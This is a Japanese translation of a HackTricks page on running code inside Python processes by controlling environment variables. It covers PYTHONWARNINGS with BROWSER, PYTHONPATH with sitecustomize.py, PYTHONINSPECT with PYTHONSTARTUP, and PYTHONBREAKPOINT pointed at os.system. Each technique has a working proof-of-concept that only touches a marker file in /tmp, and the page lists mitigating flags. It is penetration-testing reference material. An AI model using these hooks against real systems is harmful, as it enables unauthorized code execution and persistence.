# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOSのPythonアプリケーションへのインジェクション

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>`PYTHONWARNINGS`および`BROWSER`環境変数を介した攻撃

攻撃者がPythonプロセスの環境を制御できる場合、細工された警告オプションの処理中にPythonが`antigravity`モジュールをインポートすると、`PYTHONWARNINGS`と`BROWSER`の組み合わせによってコマンドが実行される可能性があります。この手法は、`antigravity`がPythonの`webbrowser`モジュールを使ってURLを開き、そのモジュールが`BROWSER`環境変数を参照することを利用します。<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>`PYTHONPATH`および`sitecustomize.py`を介した攻撃

通常の起動時、Pythonの`site`モジュールはサイト固有のパスを追加した後、`sitecustomize`という名前のモジュールのインポートを試みます。攻撃者が読み取り可能なディレクトリを`PYTHONPATH`の先頭に置けば、プロセス環境を制御する攻撃者は、対象スクリプトより前にPythonにペイロードをインポートさせることができます。`-S`フラグは`site`の自動初期化を無効にします。一方、隔離モード（`-I`）は`PYTHONPATH`を無視し、`-s`と`-E`を暗黙に指定します。<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

継承された`PYTHONPATH`ではなく、書き込み可能なユーザーサイトを通じて永続化する方法については、[Pythonの`.pth`、`.start`、および`usercustomize`起動ファイル](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize)を参照してください。

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>スクリプト実行後の`PYTHONINSPECT`および`PYTHONSTARTUP`を介した攻撃

CPython 3.13以降では、`PYTHONINSPECT=1`を設定して起動したスクリプトは、終了時に対話セッションに入ります。標準入力が端末で、PyREPLが利用可能な場合、そのセッションは対象スクリプトの**後**、プロンプトが表示される前に、`PYTHONSTARTUP`で指定されたファイルを実行します。したがって、継承された両方の変数と読み取り可能な起動ファイルを攻撃者が制御できれば、対象のスクリプトを変更せずに、対象プロセス内でコードを実行できます。これはスクリプト実行後のトリガーであり、通常の起動フックではありません。<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

古いバージョンのCPython、端末ではない標準入力、または`PYTHON_BASIC_REPL`によって基本REPLが強制される場合、この一連の動作では起動ファイルは実行されません。`-E`と`-I`は`PYTHON*`変数を無視します。この方法に依存する前に、実際のインタープリターと端末の状況を確認してください。<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>`PYTHONBREAKPOINT`を介した攻撃

Python 3.7（PEP 553）以降、組み込み関数`breakpoint()`は`sys.breakpointhook`が指すものをインポートして呼び出します。その呼び出し先は環境変数 **`PYTHONBREAKPOINT`**（`package.module.callable`）から取得されます。指定されたモジュールのインポートと呼び出し可能オブジェクトの実行は、通常デバッガーが表示されるより前に行われます。そのため、`breakpoint()`に到達するプロセス（保守・デバッグ用スクリプトでよく見られ、本番環境のコードパスに残されていることもあります）の環境を攻撃者が制御できれば、コードを実行できます。<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

`PYTHONWARNINGS`/`PYTHONPATH`とは異なり、この方法では対象が実際に`breakpoint()`を呼び出す必要があります。ただし、指定したモジュールの**インポート時の副作用**だけでも機能します（インポート可能な任意のモジュールを指定できます。たとえば、`PYTHONPATH`の先頭に置かれ、トップレベルでコードを実行するモジュールなどです）。`PYTHONBREAKPOINT=0`を設定すると、このフックは完全に無効になります。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [環境変数を使ったハッキング - elttam](https://www.elttam.com/blog/env/)
- [2] [site — サイト固有の設定フック](https://docs.python.org/3/library/site.html)
- [3] [Python のコマンドラインと環境](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — 組み込みの breakpoint() と PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython インタープリターの REPL ディスパッチ (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL の起動ファイル実行 (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
